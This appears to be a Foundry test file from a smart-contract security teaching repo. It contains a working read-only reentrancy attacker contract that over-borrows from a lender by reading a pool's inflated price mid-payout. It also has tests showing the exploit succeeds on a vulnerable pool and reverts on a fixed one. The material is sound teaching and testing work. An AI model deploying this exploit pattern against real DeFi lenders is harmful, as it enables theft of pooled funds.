// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test} from "forge-std/Test.sol";
import {MockERC20} from "../../src/common/MockERC20.sol";
import {ILPPool} from "../../src/01-reentrancy/ILPPool.sol";
import {VulnerableLPPool} from "../../src/01-reentrancy/VulnerableLPPool.sol";
import {FixedLPPool} from "../../src/01-reentrancy/FixedLPPool.sol";
import {LPCollateralLender} from "../../src/01-reentrancy/LPCollateralLender.sol";

interface IPool is ILPPool {
    function addLiquidity() external payable returns (uint256);
    function removeLiquidity(uint256 shares) external returns (uint256);
    function approve(address spender, uint256 shares) external returns (bool);
    function balanceOf(address) external view returns (uint256);
}

/// @notice Read-only reentrancy: during the pool's ETH payout, borrow from a lender that
///         prices our LP collateral with the pool's (temporarily inflated) getPrice().
contract ReadOnlyReentrancyAttacker {
    IPool public immutable pool;
    LPCollateralLender public immutable lender;
    MockERC20 public immutable loanToken;
    bool private attacking;
    uint256 public priceSeenInCallback;

    constructor(IPool pool_, LPCollateralLender lender_, MockERC20 loanToken_) {
        pool = pool_;
        lender = lender_;
        loanToken = loanToken_;
    }

    function attack(uint256 collateralShares) external payable {
        uint256 shares = pool.addLiquidity{value: msg.value}();
        pool.approve(address(lender), collateralShares);
        lender.depositCollateral(collateralShares); // fair-valued collateral, parked first

        attacking = true;
        pool.removeLiquidity(shares - collateralShares); // triggers receive() mid-update
        attacking = false;
    }

    receive() external payable {
        if (!attacking) return;
        // Pool has burned our shares but not yet reduced totalEth: price is inflated.
        priceSeenInCallback = pool.getPrice();
        lender.borrow(lender.maxBorrow(address(this)));
    }
}

contract ReadOnlyReentrancyTest is Test {
    MockERC20 internal usd;
    address internal honestLp = makeAddr("honestLp");

    function _setUp(IPool pool) internal returns (LPCollateralLender lender, ReadOnlyReentrancyAttacker attacker) {
        usd = new MockERC20("USD", "USD", 18);
        lender = new LPCollateralLender(pool, usd);
        usd.mint(address(lender), 10_000 ether); // lender liquidity

        vm.deal(honestLp, 1_000 ether);
        vm.prank(honestLp);
        pool.addLiquidity{value: 1_000 ether}();

        attacker = new ReadOnlyReentrancyAttacker(pool, lender, usd);
        vm.deal(address(attacker), 0);
    }

    function test_exploit_readOnlyReentrancy_overBorrow() public {
        IPool pool = IPool(address(new VulnerableLPPool()));
        (LPCollateralLender lender, ReadOnlyReentrancyAttacker attacker) = _setUp(pool);

        // 9,000 ETH in, keep 100 shares as collateral (fair value 100 ETH => fair max borrow 80).
        attacker.attack{value: 9_000 ether}(100 ether);

        // In the callback: totalEth = 10,000 ETH, totalSupply = 1,100 shares -> price ~9.09 ETH.
        assertApproxEqRel(attacker.priceSeenInCallback(), 9.0909e18, 0.001e18);
        uint256 borrowed = usd.balanceOf(address(attacker));
        assertGt(borrowed, 700 ether, "borrowed ~727 against 100 ETH of collateral");

        // After the tx, the true collateral value is back to 100 ETH: lender holds bad debt.
        uint256 fairValue = (lender.collateralShares(address(attacker)) * pool.getPrice()) / 1e18;
        assertEq(fairValue, 100 ether);
        assertGt(lender.debt(address(attacker)), fairValue * 7, "debt is >7x the collateral");
        // Attacker got its 8,900 ETH back AND keeps ~727 USD: walking away is pure profit.
        assertEq(address(attacker).balance, 8_900 ether);
    }

    function test_fix_readOnlyReentrancy_reverts() public {
        IPool pool = IPool(address(new FixedLPPool()));
        (, ReadOnlyReentrancyAttacker attacker) = _setUp(pool);

        // getPrice() reverts while the pool is locked -> receive() reverts -> payout fails.
        vm.expectRevert(FixedLPPool.TransferFailed.selector);
        attacker.attack{value: 9_000 ether}(100 ether);
    }

    function test_fix_priceConsistentOutsideCallback() public {
        FixedLPPool pool = new FixedLPPool();
        _setUp(IPool(address(pool)));
        vm.deal(address(this), 500 ether);
        uint256 shares = pool.addLiquidity{value: 500 ether}();
        pool.removeLiquidity(shares / 2);
        assertEq(pool.getPrice(), 1e18, "price unchanged by honest add/remove");
    }

    receive() external payable {}
}
